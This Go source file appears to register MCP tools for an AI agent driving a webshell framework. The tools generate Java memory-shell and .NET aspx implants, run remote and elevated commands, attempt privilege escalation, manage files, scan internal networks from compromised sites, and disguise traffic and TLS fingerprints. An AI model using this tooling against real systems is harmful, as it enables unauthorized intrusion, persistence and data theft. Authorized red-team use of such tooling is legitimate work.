package mcpserver

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"path/filepath"
	"reflect"
	"slices"
	"strconv"
	"strings"
	"time"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"noone/internal/app"
	"noone/internal/assets"
	"noone/internal/cmdexec"
	"noone/internal/comm/traffic"
	"noone/internal/dbmanager"
	"noone/internal/desktopscreenshot"
	"noone/internal/dotnetcontainer"
	"noone/internal/fsmanager"
	"noone/internal/httpdownload"
	"noone/internal/httprepeater"
	"noone/internal/javacontainer"
	"noone/internal/javaexec"
	"noone/internal/javagen"
	"noone/internal/javainspector"
	"noone/internal/opsec"
	"noone/internal/portscan"
	"noone/internal/privilege"
	"noone/internal/procnet"
	"noone/internal/recon"
	"noone/internal/scriptgen"
	"noone/internal/store"
)

type ToolMetadata struct {
	Name          string `json:"name"`
	Description   string `json:"description"`
	Category      string `json:"category,omitempty"`
	RequiredScope string `json:"required_scope,omitempty"`
}

type ToolSpec struct {
	Name          string
	Description   string
	Category      string
	RequiredScope string
	AuditActions  []string
	InputType     reflect.Type
	Register      func(srv *mcp.Server, opsecEnabled bool)
}

func newToolSpec[In any](
	name, description, category, requiredScope string,
	auditActions []string,
	handler mcp.ToolHandlerFor[In, map[string]any],
) ToolSpec {
	var zero In
	return ToolSpec{
		Name:          name,
		Description:   description,
		Category:      category,
		RequiredScope: requiredScope,
		AuditActions:  auditActions,
		InputType:     reflect.TypeOf(zero),
		Register: func(srv *mcp.Server, opsecEnabled bool) {
			wrapped := func(ctx context.Context, req *mcp.CallToolRequest, in In) (*mcp.CallToolResult, map[string]any, error) {
				res, out, err := handler(ctx, req, in)
				return res, annotateToolOpsecForInput(ctx, name, any(in), res, out), err
			}
			registeredDescription := description
			if opsecEnabled {
				if op, ok := opsec.ToolOperation(name); ok && op.NoOpsec && !strings.HasPrefix(registeredDescription, "[NO OPSEC] ") {
					registeredDescription = "[NO OPSEC] " + registeredDescription
				}
			}
			mcp.AddTool(srv, &mcp.Tool{
				Name:        name,
				Description: registeredDescription,
			}, wrapped)
		},
	}
}

func (s *Server) opsecEnabled(ctx context.Context) bool {
	if enabled, ok := ctx.Value(opsecEnabledContextKey{}).(bool); ok {
		return enabled
	}
	if s.app == nil {
		return true
	}
	enabled, err := s.app.OpsecEnabled(ctx)
	if err != nil {
		return true
	}
	return enabled
}

func (s *Server) toolsForOpsec(opsecEnabled bool) []ToolSpec {
	var specs []ToolSpec
	specs = append(specs, s.siteOnboardingTools()...)
	specs = append(specs, s.trafficProfileTools()...)
	specs = append(specs, s.diagTools()...)
	specs = append(specs, s.diagPluginTools()...)
	specs = append(specs, s.portScanTools()...)
	specs = append(specs, s.reconTools()...)
	specs = append(specs, s.procNetTools()...)
	specs = append(specs, s.httpRepeaterTools()...)
	specs = append(specs, s.httpDownloadTools()...)
	specs = append(specs, s.javaContainerTools()...)
	specs = append(specs, s.dotnetContainerTools()...)
	specs = append(specs, s.dotNetConfigAuditTools()...)
	specs = append(specs, s.dotNetNativeTools()...)
	specs = append(specs, s.javaCodeExecTools()...)
	specs = append(specs, s.javaInspectorTools()...)
	specs = append(specs, s.targetToolkitTools()...)
	specs = append(specs, s.fileReadTools()...)
	specs = append(specs, s.fileWriteTools()...)
	specs = append(specs, s.cmdExecTools()...)
	specs = append(specs, s.privilegeTools()...)
	specs = append(specs, s.pluginManageTools()...)
	specs = append(specs, s.databaseTools()...)
	if opsecEnabled {
		for i := range specs {
			if op, ok := opsec.ToolOperation(specs[i].Name); ok && op.NoOpsec && !strings.HasPrefix(specs[i].Description, "[NO OPSEC] ") {
				specs[i].Description = "[NO OPSEC] " + specs[i].Description
			}
		}
	}
	return specs
}

func (s *Server) Tools() []ToolSpec {
	return s.toolsForOpsec(s.opsecEnabled(context.Background()))
}

func (s *Server) ToolMetadata() []ToolMetadata {
	specs := s.Tools()
	out := make([]ToolMetadata, 0, len(specs))
	for _, spec := range specs {
		out = append(out, ToolMetadata{
			Name:          spec.Name,
			Description:   spec.Description,
			Category:      spec.Category,
			RequiredScope: spec.RequiredScope,
		})
	}
	return out
}

type upgradeTransportArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target site ID"`
	Preferred string `json:"preferred,omitempty" jsonschema:"Preferred stream transport: auto, websocket, grpc_stream, or http_duplex"`
}

type emptyArgs struct{}

type siteIDArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target site ID"`
}

type createSiteArgs struct {
	Name              string                  `json:"name" jsonschema:"Human-readable site name"`
	Runtime           string                  `json:"runtime" jsonschema:"Target runtime: java, php, dotnet, nodejs, or asp"`
	GroupID           string                  `json:"group_id,omitempty" jsonschema:"Optional site group ID (defaults to 'default')"`
	Endpoint          string                  `json:"endpoint,omitempty" jsonschema:"Optional deployed HTTP, HTTPS, WS, or WSS endpoint URL (can also be set later with update_site)"`
	ProxyMode         string                  `json:"proxy_mode,omitempty" jsonschema:"Optional proxy mode: direct (or none), external_proxy (or url), or site_proxy (or site)"`
	ProxyURL          string                  `json:"proxy_url,omitempty" jsonschema:"Optional HTTP, HTTPS, or SOCKS5 proxy URL (e.g. http://127.0.0.1:8080 or socks5://127.0.0.1:1080)"`
	ProxySiteID       string                  `json:"proxy_site_id,omitempty" jsonschema:"Optional upstream managed site ID for site_proxy chaining (mutually exclusive with proxy_url; all upstream hops require active MCP site permissions)"`
	TLSVerify         bool                    `json:"tls_verify,omitempty" jsonschema:"Enable strict HTTPS/WSS certificate verification (default false)"`
	CACertPEM         string                  `json:"ca_cert_pem,omitempty" jsonschema:"Optional custom CA certificate PEM for HTTPS/WSS verification"`
	TLSFingerprint    string                  `json:"tls_fingerprint,omitempty" jsonschema:"Optional uTLS browser fingerprint preset: random (default), chrome, chrome_120, edge, firefox, safari, ios, android, randomized, or custom"`
	TLSJA3            string                  `json:"tls_ja3,omitempty" jsonschema:"Optional 5-field JA3 full string when tls_fingerprint is custom"`
	CustomHeaders     map[string]string       `json:"custom_headers,omitempty" jsonschema:"Optional custom HTTP headers sent with every NNEP request (e.g. traffic gate headers from download_script connection_patch.suggested_headers)"`
	CustomQueryParams map[string]string       `json:"custom_query_params,omitempty" jsonschema:"Optional custom URL query parameters appended to every NNEP request (e.g. traffic gate params from download_script connection_patch.suggested_query_params)"`
	TrafficProfile    *traffic.TrafficProfile `json:"traffic_profile,omitempty" jsonschema:"Optional versioned HTTP traffic profile controlling method, carrier, encoding, and response wrapper"`
	TrafficProfileID  string                  `json:"traffic_profile_id,omitempty" jsonschema:"Optional ID of a traffic profile from the template library"`
}

type updateSiteArgs struct {
	SiteID            string                  `json:"site_id" jsonschema:"Target site ID"`
	GroupID           *string                 `json:"group_id,omitempty" jsonschema:"Optional site group ID (empty string moves site to 'default')"`
	Name              *string                 `json:"name,omitempty" jsonschema:"Updated site name"`
	Runtime           *string                 `json:"runtime,omitempty" jsonschema:"Target runtime: java, php, dotnet, nodejs, or asp"`
	Endpoint          *string                 `json:"endpoint,omitempty" jsonschema:"Deployed HTTP, HTTPS, WS, or WSS endpoint URL"`
	ProxyMode         *string                 `json:"proxy_mode,omitempty" jsonschema:"Optional proxy mode: direct (or none), external_proxy (or url), or site_proxy (or site)"`
	ProxyURL          *string                 `json:"proxy_url,omitempty" jsonschema:"Optional HTTP, HTTPS, or SOCKS5 proxy URL (empty string clears proxy)"`
	ProxySiteID       *string                 `json:"proxy_site_id,omitempty" jsonschema:"Optional upstream managed site ID for site_proxy chaining (empty string clears site proxy; all upstream hops require active MCP site permissions)"`
	TLSVerify         *bool                   `json:"tls_verify,omitempty" jsonschema:"Enable strict HTTPS/WSS certificate verification"`
	CACertPEM         *string                 `json:"ca_cert_pem,omitempty" jsonschema:"Custom CA certificate PEM"`
	TLSFingerprint    *string                 `json:"tls_fingerprint,omitempty" jsonschema:"Optional uTLS browser fingerprint preset (empty string inherits from traffic profile or random browser)"`
	TLSJA3            *string                 `json:"tls_ja3,omitempty" jsonschema:"Optional 5-field JA3 full string when tls_fingerprint is custom"`
	CustomHeaders     map[string]string       `json:"custom_headers,omitempty" jsonschema:"Optional custom HTTP headers sent with every NNEP request (pass {} to clear; omit to preserve existing)"`
	CustomQueryParams map[string]string       `json:"custom_query_params,omitempty" jsonschema:"Optional custom URL query parameters appended to every NNEP request (pass {} to clear; omit to preserve existing)"`
	TrafficProfile    *traffic.TrafficProfile `json:"traffic_profile,omitempty" jsonschema:"Updated versioned HTTP traffic profile"`
	TrafficProfileID  *string                 `json:"traffic_profile_id,omitempty" jsonschema:"Optional traffic profile library ID"`
}

type downloadScriptArgs struct {
	SiteID           string                   `json:"site_id" jsonschema:"Target site ID"`
	SaveAs           string                   `json:"save_as,omitempty" jsonschema:"Optional relative path inside workspace downloads/scripts directory (defaults to <site_id>/<filename>)"`
	Profile          string                   `json:"profile,omitempty" jsonschema:"Optional deployment profile ID"`
	JavaOptions      *javagen.JavaOptions     `json:"java_options,omitempty" jsonschema:"Optional advanced Java generation options (container, component, server_version, target_jdk, debug, by_pass_java_module, shrink, lambda_suffix, static_initialize, injector_helper_class_name, obfuscation, obfuscation_scope, packer, url_pattern, class_name, traffic_match, traffic_profile, probe ({enabled, method: ResponseBody|ResponseHeader, resp_header_name})); components include javax and Jakarta variants (e.g. Filter/JakartaFilter, Valve/JakartaValve, Listener/JakartaListener, Servlet/JakartaServlet, Interceptor/JakartaInterceptor, ControllerHandler/JakartaControllerHandler, RawWebSocket/JakartaRawWebSocket), agent injectors, Jetty Customizer, and Spring WebFlux WebFilter/NettyHandler/HandlerMethod/HandlerFunction"`
	DotNetOptions    *scriptgen.DotNetOptions `json:"dotnet_options,omitempty" jsonschema:"Optional .NET options. Builtin mode accepts target_version. Advanced mode emits a single self-contained artifact and accepts mode, container, component, target_version, packer (aspx|ashx|cs for iis_aspnet; cs for aspnet_core), async, url_pattern, route_pattern, http_methods (inherits traffic_profile method when omitted), action_name, namespace, class_name (randomized when omitted), and assembly_name"`
	TrafficProfile   *traffic.TrafficProfile  `json:"traffic_profile,omitempty" jsonschema:"Optional explicit target HTTP traffic profile for script compilation without mutating the site active profile"`
	TrafficProfileID string                   `json:"traffic_profile_id,omitempty" jsonschema:"Optional traffic profile library ID"`
	IncludeContent   bool                     `json:"include_content,omitempty" jsonschema:"If true, also include the full script text in the tool response (default false; script is always written to local_path)"`
}

type confirmDeploymentArgs struct {
	SiteID             string `json:"site_id" jsonschema:"Target site ID"`
	TrafficProfileHash string `json:"traffic_profile_hash" jsonschema:"Pending or active traffic profile contract hash"`
}

type exportSiteShareLinksArgs struct {
	SiteIDs      []string `json:"site_ids" jsonschema:"One or more active site IDs to export as noone://site/v1/... share links"`
	IncludeProxy *bool    `json:"include_proxy,omitempty" jsonschema:"Include configured proxy_url in generated share links (default true)"`
}

type importSiteShareLinksArgs struct {
	RawText           string   `json:"raw_text,omitempty" jsonschema:"Text containing one or more noone://site/v1/... share links (can include surrounding chat text)"`
	Links             []string `json:"links,omitempty" jsonschema:"Optional explicit list of noone://site/v1/... share links"`
	GroupID           string   `json:"group_id,omitempty" jsonschema:"Target site group ID (defaults to 'default')"`
	PreserveGroupPath bool     `json:"preserve_group_path,omitempty" jsonschema:"Match or create nested site groups from each link's source group_path"`
	ConflictPolicy    string   `json:"conflict_policy,omitempty" jsonschema:"Conflict resolution when (endpoint, runtime) already exists: update_existing (default), skip_existing, or create"`
	ProxyMode         string   `json:"proxy_mode,omitempty" jsonschema:"Proxy handling mode: keep (default), clear, or override"`
	OverrideProxyURL  string   `json:"override_proxy_url,omitempty" jsonschema:"Replacement proxy URL when proxy_mode is override"`
	NameOverride      string   `json:"name_override,omitempty" jsonschema:"Optional site name override when importing a single share link"`
}

type previewTrafficProfileArgs struct {
	TrafficProfile   *traffic.TrafficProfile `json:"traffic_profile,omitempty" jsonschema:"Inline versioned HTTP traffic profile to validate and preview"`
	TrafficProfileID string                  `json:"traffic_profile_id,omitempty" jsonschema:"Optional ID of a stored traffic profile to load and preview"`
	Sample           string                  `json:"sample,omitempty" jsonschema:"Optional sample payload bytes used to render the wire preview"`
}

type listSnapshotsArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target site ID"`
	Limit  int    `json:"limit,omitempty" jsonschema:"Maximum snapshots to return (default 20)"`
}

type getSnapshotArgs struct {
	SiteID     string `json:"site_id" jsonschema:"Target site ID"`
	SnapshotID string `json:"snapshot_id,omitempty" jsonschema:"Optional snapshot run_id; defaults to latest succeeded snapshot"`
	Format     string `json:"format,omitempty" jsonschema:"summary (<=2048B default) or full"`
}

type collectSnapshotArgs struct {
	SiteID         string `json:"site_id" jsonschema:"Target site ID (requires per-site diag:read authorization)"`
	IdempotencyKey string `json:"idempotency_key,omitempty" jsonschema:"Optional idempotency key for deduplication"`
}

type scanRiskPortsArgs struct {
	SiteID                 string `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	IP                     string `json:"ip,omitempty" jsonschema:"Target IP address or host to probe from the site (default 127.0.0.1)"`
	Ports                  []int  `json:"ports,omitempty" jsonschema:"Optional explicit TCP port list (1-65535); defaults to common high-risk ports when omitted"`
	PortsExpr              string `json:"ports_expr,omitempty" jsonschema:"Optional comma-separated ports or ranges such as '22,80,8000-8010'"`
	IncludeCommonRiskPorts bool   `json:"include_common_risk_ports,omitempty" jsonschema:"Include built-in common high-risk ports in addition to explicit ports"`
	TimeoutMS              int    `json:"timeout_ms,omitempty" jsonschema:"Per-port TCP connect timeout in milliseconds (100-5000, default 800)"`
	Concurrency            int    `json:"concurrency,omitempty" jsonschema:"Maximum concurrent TCP probes (1-128, default 64)"`
	GrabBanners            bool   `json:"grab_banners,omitempty" jsonschema:"Capture TCP service banners from open ports after the port scan"`
	Fingerprint            bool   `json:"fingerprint,omitempty" jsonschema:"Identify service product and version fingerprints from open ports and banners"`
	BannerTimeoutMS        int    `json:"banner_timeout_ms,omitempty" jsonschema:"Banner capture timeout per open port in milliseconds (100-5000)"`
	BannerMaxBytes         int    `json:"banner_max_bytes,omitempty" jsonschema:"Maximum banner bytes to read per open port (64-8192)"`
	UDPProbePorts          []int  `json:"udp_probe_ports,omitempty" jsonschema:"Optional UDP ports to probe from the site after the TCP scan (max 256)"`
	UDPPayloadHex          string `json:"udp_payload_hex,omitempty" jsonschema:"Optional hexadecimal UDP probe payload, mutually exclusive with udp_payload_text"`
	UDPPayloadText         string `json:"udp_payload_text,omitempty" jsonschema:"Optional UTF-8 UDP probe payload, mutually exclusive with udp_payload_hex"`
	UDPTimeoutMS           int    `json:"udp_timeout_ms,omitempty" jsonschema:"UDP probe response timeout in milliseconds (100-10000)"`
	UDPMaxBytes            int    `json:"udp_max_bytes,omitempty" jsonschema:"Maximum UDP response bytes to capture (64-65536)"`
	EnhancedBudgetMS       int    `json:"enhanced_budget_ms,omitempty" jsonschema:"Overall time budget for banner, fingerprint, and UDP enhancement in milliseconds (300-15000)"`
}

type reconDNSBulkArgs struct {
	SiteID       string   `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	Names        []string `json:"names" jsonschema:"DNS names to resolve in bulk (1-256 entries)"`
	RecordType   string   `json:"record_type,omitempty" jsonschema:"DNS record type: A (default), AAAA, CNAME, MX, TXT, NS, PTR, SRV, CAA, SOA, or ANY"`
	ResolverMode string   `json:"resolver_mode,omitempty" jsonschema:"DNS resolution mode: dns (default, query server over UDP/TCP) or system (target OS system resolver; omit server and server_port)"`
	Server       string   `json:"server,omitempty" jsonschema:"Optional DNS resolver IP or host; empty uses the target host resolver in dns mode"`
	ServerPort   int      `json:"server_port,omitempty" jsonschema:"DNS resolver port (default 53, dns mode only)"`
	TimeoutMS    int      `json:"timeout_ms,omitempty" jsonschema:"Per-name DNS timeout in milliseconds (100-10000, default 3000)"`
	Concurrency  int      `json:"concurrency,omitempty" jsonschema:"Concurrent DNS query count (1-32, default 8)"`
}

type reconDNSQueryArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	Name         string `json:"name" jsonschema:"DNS name to query"`
	RecordType   string `json:"record_type,omitempty" jsonschema:"DNS record type: A (default), AAAA, CNAME, MX, TXT, NS, PTR, SRV, CAA, SOA, or ANY"`
	ResolverMode string `json:"resolver_mode,omitempty" jsonschema:"DNS resolution mode: dns (default, query server over UDP/TCP) or system (target OS system resolver; omit server and server_port)"`
	Server       string `json:"server,omitempty" jsonschema:"Optional DNS resolver IP or host; empty uses the target host resolver in dns mode"`
	ServerPort   int    `json:"server_port,omitempty" jsonschema:"DNS resolver port (default 53, dns mode only)"`
	TimeoutMS    int    `json:"timeout_ms,omitempty" jsonschema:"DNS query timeout in milliseconds (100-10000, default 3000)"`
}

type reconTCPProbeArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	Host         string `json:"host" jsonschema:"Target host or IP address for the TCP probe"`
	Port         int    `json:"port" jsonschema:"Target TCP port (1-65535)"`
	PayloadHex   string `json:"payload_hex,omitempty" jsonschema:"Optional hexadecimal TCP payload, mutually exclusive with payload_text"`
	PayloadText  string `json:"payload_text,omitempty" jsonschema:"Optional UTF-8 TCP payload, mutually exclusive with payload_hex"`
	ReadResponse *bool  `json:"read_response,omitempty" jsonschema:"Whether to read a TCP response after connecting and sending the payload (default true)"`
	TimeoutMS    int    `json:"timeout_ms,omitempty" jsonschema:"Connect and read timeout in milliseconds (100-15000, default 3000)"`
	MaxBytes     int    `json:"max_bytes,omitempty" jsonschema:"Maximum response bytes to capture (64-65536, default 8192)"`
}

type reconICMPProbeArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	Host      string `json:"host" jsonschema:"Target host or IP address for the ICMP echo probe"`
	TimeoutMS int    `json:"timeout_ms,omitempty" jsonschema:"Probe timeout in milliseconds (100-15000, default 3000)"`
}

type reconUDPProbeArgs struct {
	SiteID         string `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	Host           string `json:"host" jsonschema:"Target host or IP address for the UDP datagram"`
	Port           int    `json:"port" jsonschema:"Target UDP port (1-65535)"`
	PayloadHex     string `json:"payload_hex,omitempty" jsonschema:"Optional hexadecimal UDP payload, mutually exclusive with payload_text"`
	PayloadText    string `json:"payload_text,omitempty" jsonschema:"Optional UTF-8 UDP payload, mutually exclusive with payload_hex"`
	ExpectResponse *bool  `json:"expect_response,omitempty" jsonschema:"Whether to wait for a UDP response (default true); false returns status sent after transmitting the datagram"`
	TimeoutMS      int    `json:"timeout_ms,omitempty" jsonschema:"Response timeout in milliseconds (100-10000, default 1500)"`
	MaxBytes       int    `json:"max_bytes,omitempty" jsonschema:"Maximum response bytes to capture (64-65536, default 4096)"`
}

type reconHostPortProbeArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target site ID (requires per-site port:scan authorization)"`
	Host      string `json:"host" jsonschema:"Target host or IP address for the protocol probe"`
	Port      int    `json:"port,omitempty" jsonschema:"Optional target port; defaults to the protocol standard port"`
	TimeoutMS int    `json:"timeout_ms,omitempty" jsonschema:"Probe timeout in milliseconds (200-15000)"`
}

type inspectProcessPortsArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target site ID (requires per-site proc:read authorization)"`
	Mode      string `json:"mode,omitempty" jsonschema:"Collection mode: all (default), proc, or net"`
	TimeoutMS int    `json:"timeout_ms,omitempty" jsonschema:"Command timeout in milliseconds (1000-20000, default 8000)"`
}

type sendHTTPRequestArgs struct {
	SiteID          string                      `json:"site_id" jsonschema:"Target site ID (requires per-site http:send authorization)"`
	Method          string                      `json:"method,omitempty" jsonschema:"HTTP method: GET (default), POST, PUT, DELETE, PATCH, HEAD, or OPTIONS"`
	URL             string                      `json:"url" jsonschema:"Target HTTP or HTTPS URL (defaults to http:// scheme when omitted)"`
	QueryParams     []httprepeater.KeyValue     `json:"query_params,omitempty" jsonschema:"Optional query parameters replacing any URL query string"`
	Headers         []httprepeater.KeyValue     `json:"headers,omitempty" jsonschema:"Optional HTTP request headers"`
	BodyType        string                      `json:"body_type,omitempty" jsonschema:"Request body format: none (default), json, form_data, urlencoded, raw, or xml"`
	BodyText        string                      `json:"body_text,omitempty" jsonschema:"Request body text when body_type is json, xml, or raw"`
	FormData        []httprepeater.FormDataItem `json:"form_data,omitempty" jsonschema:"Multipart form-data items when body_type is form_data"`
	URLEncoded      []httprepeater.KeyValue     `json:"urlencoded,omitempty" jsonschema:"URL-encoded form fields when body_type is urlencoded"`
	Auth            *httprepeater.AuthConfig    `json:"auth,omitempty" jsonschema:"Optional request authentication (none, basic, bearer, or api_key)"`
	TimeoutMS       int                         `json:"timeout_ms,omitempty" jsonschema:"Request timeout in milliseconds (500-25000, default 10000)"`
	FollowRedirects bool                        `json:"follow_redirects,omitempty" jsonschema:"Whether to follow HTTP 3xx redirects (default false)"`
	InsecureTLS     *bool                       `json:"insecure_tls,omitempty" jsonschema:"Skip TLS certificate verification for HTTPS requests (default true)"`
	MaxBodyBytes    int                         `json:"max_body_bytes,omitempty" jsonschema:"Maximum response body bytes to capture (1024-4194304, default 2097152)"`
}

func resolveMCPHTTPRepeaterRequest(args sendHTTPRequestArgs) httprepeater.SendRequest {
	method := strings.TrimSpace(args.Method)
	if method == "" {
		method = "GET"
	}
	rawURL := strings.TrimSpace(args.URL)
	if rawURL != "" && !strings.Contains(rawURL, "://") {
		rawURL = "http://" + rawURL
	}
	timeoutMS := args.TimeoutMS
	if timeoutMS <= 0 {
		timeoutMS = httprepeater.DefaultTimeoutMS
	}
	timeoutMS = max(httprepeater.MinTimeoutMS, min(httprepeater.MaxTimeoutMS, timeoutMS))

	maxBodyBytes := args.MaxBodyBytes
	if maxBodyBytes <= 0 {
		maxBodyBytes = httprepeater.DefaultMaxBodyBytes
	}
	maxBodyBytes = max(httprepeater.MinMaxBodyBytes, min(httprepeater.MaxBodyBytesLimit, maxBodyBytes))

	insecureTLS := true
	if args.InsecureTLS != nil {
		insecureTLS = *args.InsecureTLS
	}
	var auth httprepeater.AuthConfig
	if args.Auth != nil {
		auth = *args.Auth
	}

	return httprepeater.SendRequest{
		Method:          method,
		URL:             rawURL,
		QueryParams:     args.QueryParams,
		Headers:         args.Headers,
		BodyType:        args.BodyType,
		BodyText:        args.BodyText,
		FormData:        args.FormData,
		URLEncoded:      args.URLEncoded,
		Auth:            auth,
		TimeoutMS:       timeoutMS,
		FollowRedirects: args.FollowRedirects,
		InsecureTLS:     &insecureTLS,
		MaxBodyBytes:    maxBodyBytes,
	}
}

type fileListArgs struct {
	SiteID   string `json:"site_id" jsonschema:"Target site ID (requires per-site file:read authorization)"`
	Path     string `json:"path,omitempty" jsonschema:"Remote directory path"`
	Page     int    `json:"page,omitempty" jsonschema:"Page number (default 1)"`
	PageSize int    `json:"page_size,omitempty" jsonschema:"Entries per page (default 100, max 500)"`
	Sort     string `json:"sort,omitempty" jsonschema:"Sort field: name, mtime, or size"`
	Order    string `json:"order,omitempty" jsonschema:"Sort order: asc or desc"`
}

type fileReadArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target site ID (requires per-site file:read authorization)"`
	Path      string `json:"path" jsonschema:"Remote file path"`
	Mode      string `json:"mode,omitempty" jsonschema:"bytes (default) or lines"`
	Offset    int64  `json:"offset,omitempty" jsonschema:"Byte offset (for bytes mode)"`
	StartLine int    `json:"start_line,omitempty" jsonschema:"1-indexed start line (for lines mode)"`
	Limit     int    `json:"limit,omitempty" jsonschema:"Max bytes (<=524288) or max lines (<=1000)"`
}

type fileDownloadArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target site ID (requires per-site file:read authorization)"`
	Path   string `json:"path" jsonschema:"Remote file path to download"`
	SaveAs string `json:"save_as,omitempty" jsonschema:"Relative filename inside this site's workspace downloads directory"`
}

type fileWriteArgs struct {
	SiteID        string `json:"site_id" jsonschema:"Target site ID (requires per-site file:write authorization)"`
	Path          string `json:"path" jsonschema:"Remote file path"`
	Content       string `json:"content" jsonschema:"UTF-8 text content (max 512 KiB)"`
	CreateParents bool   `json:"create_parents,omitempty" jsonschema:"Create missing parent directories"`
	Overwrite     *bool  `json:"overwrite,omitempty" jsonschema:"Overwrite existing file (default true)"`
}

type fileUploadArgs struct {
	SiteID        string `json:"site_id" jsonschema:"Target site ID (requires per-site file:write authorization)"`
	Path          string `json:"path" jsonschema:"Remote destination file path"`
	ContentBase64 string `json:"content_base64,omitempty" jsonschema:"Base64-encoded file bytes (max 2 MiB decoded; mutually exclusive with local_path)"`
	LocalPath     string `json:"local_path,omitempty" jsonschema:"Local file path inside this site's workspace downloads directory (mutually exclusive with content_base64)"`
	CreateParents bool   `json:"create_parents,omitempty" jsonschema:"Create missing parent directories"`
	Overwrite     *bool  `json:"overwrite,omitempty" jsonschema:"Overwrite existing remote file (default true)"`
}

// Fits below the 4 MiB MCP JSON-RPC HTTP body limit after Base64 expansion (~2.67 MiB).
const maxMCPInlineUploadBytes = 2 << 20

type fileDeleteArgs struct {
	SiteID    string `json:"site_id" jsonschema:"Target site ID (requires per-site file:write authorization)"`
	Path      string `json:"path" jsonschema:"Remote file or directory path"`
	Recursive bool   `json:"recursive,omitempty" jsonschema:"Recursively delete directory (default false)"`
}

type fileArchiveArgs struct {
	SiteID      string   `json:"site_id" jsonschema:"Target site ID (requires per-site file:write authorization)"`
	Paths       []string `json:"paths" jsonschema:"One or more remote file or directory paths to include in the archive"`
	Output      string   `json:"output" jsonschema:"Destination remote .zip archive file path"`
	Format      string   `json:"format,omitempty" jsonschema:"Archive format (default zip)"`
	Level       *int     `json:"level,omitempty" jsonschema:"Compression level from 0 (store) to 9 (best compression), default 6"`
	Password    string   `json:"password,omitempty" jsonschema:"Optional password for traditional PKZIP (ZipCrypto) encryption"`
	Overwrite   bool     `json:"overwrite,omitempty" jsonschema:"If true, overwrite an existing archive at output (default false)"`
	IncludeRoot *bool    `json:"include_root,omitempty" jsonschema:"If true (default), preserve top-level directory names inside the archive"`
}

type fileCopyArgs struct {
	SiteID        string `json:"site_id" jsonschema:"Target site ID (requires per-site file:write authorization)"`
	Path          string `json:"path" jsonschema:"Source remote file or directory path"`
	NewPath       string `json:"new_path" jsonschema:"Destination remote file or directory path"`
	Overwrite     bool   `json:"overwrite,omitempty" jsonschema:"If true, overwrite existing destination files (default false)"`
	Recursive     *bool  `json:"recursive,omitempty" jsonschema:"If true (default), recursively copy directories"`
	CreateParents bool   `json:"create_parents,omitempty" jsonschema:"Create missing destination parent directories (default false)"`
}

type fileArchiveListArgs struct {
	SiteID   string `json:"site_id" jsonschema:"Target site ID (requires per-site file:read authorization)"`
	Archive  string `json:"archive" jsonschema:"Remote .zip archive file path"`
	Format   string `json:"format,omitempty" jsonschema:"Archive format (default zip)"`
	Page     int    `json:"page,omitempty" jsonschema:"Page number (default 1)"`
	PageSize int    `json:"page_size,omitempty" jsonschema:"Entries per page (default 200, max 1000)"`
	Filter   string `json:"filter,omitempty" jsonschema:"Optional case-insensitive entry name substring filter"`
	Password string `json:"password,omitempty" jsonschema:"Optional archive password when inspecting an encrypted ZIP"`
}

type fileArchiveExtractArgs struct {
	SiteID        string `json:"site_id" jsonschema:"Target site ID (requires per-site file:write authorization)"`
	Archive       string `json:"archive" jsonschema:"Remote .zip archive file path"`
	Output        string `json:"output" jsonschema:"Destination directory for safe extraction"`
	Format        string `json:"format,omitempty" jsonschema:"Archive format (default zip)"`
	Overwrite     bool   `json:"overwrite,omitempty" jsonschema:"If true, overwrite existing destination files (default false)"`
	MaxFiles      *int   `json:"max_files,omitempty" jsonschema:"Optional cap on extracted file/symlink entries (default 200000)"`
	MaxTotalBytes *int64 `json:"max_total_bytes,omitempty" jsonschema:"Optional cap on total extracted bytes (default 536870912)"`
	Password      string `json:"password,omitempty" jsonschema:"Optional password for traditional PKZIP (ZipCrypto) encrypted entries"`
}

type execCommandArgs struct {
	SiteID          string `json:"site_id" jsonschema:"Target site ID (requires per-site cmd:exec authorization)"`
	Cmd             string `json:"cmd" jsonschema:"Command string to execute on the remote host"`
	Cwd             string `json:"cwd,omitempty" jsonschema:"Optional working directory path"`
	Shell           string `json:"shell,omitempty" jsonschema:"Optional shell mode: auto (default), sh, bash, cmd, or powershell"`
	ShellPath       string `json:"shell_path,omitempty" jsonschema:"Optional absolute POSIX shell executable path (for example /bin/sh or /bin/bash); takes precedence over shell"`
	CommandTemplate string `json:"command_template,omitempty" jsonschema:"Optional command wrapper template; use {{command}} as the placeholder for the operator command"`
	Encoding        string `json:"encoding,omitempty" jsonschema:"Optional output character encoding: auto (default, auto-detects UTF-8/GBK/GB18030/Big5/Shift_JIS/EUC-KR/UTF-16/Windows-1252), utf-8, gbk, gb18030, big5, shift_jis, euc-kr, utf-16le, utf-16be, or windows-1252"`
	Identity        string `json:"identity,omitempty" jsonschema:"Optional execution identity: original (default) or elevated"`
	TimeoutMS       int    `json:"timeout_ms,omitempty" jsonschema:"Optional command timeout in milliseconds (default 10000, max 25000)"`
}

type elevateSiteArgs struct {
	SiteID        string   `json:"site_id" jsonschema:"Target site ID (requires per-site priv:manage authorization)"`
	AllowFileDrop bool     `json:"allow_file_drop,omitempty" jsonschema:"Allow privilege chains that create temporary files on the target"`
	Chains        []string `json:"chains,omitempty" jsonschema:"Optional explicit privilege chain IDs to attempt in order"`
}

type listPluginsArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target site ID (requires per-site plugin:manage authorization)"`
}

type loadPluginArgs struct {
	SiteID        string `json:"site_id" jsonschema:"Target site ID (requires per-site plugin:manage authorization)"`
	BuiltinID     string `json:"builtin_id,omitempty" jsonschema:"Optional built-in plugin ID to pre-stage (e.g. diag.sys_info, fs.manager, cmd.exec, net.port_scan, sys.proc_net, net.http_repeater)"`
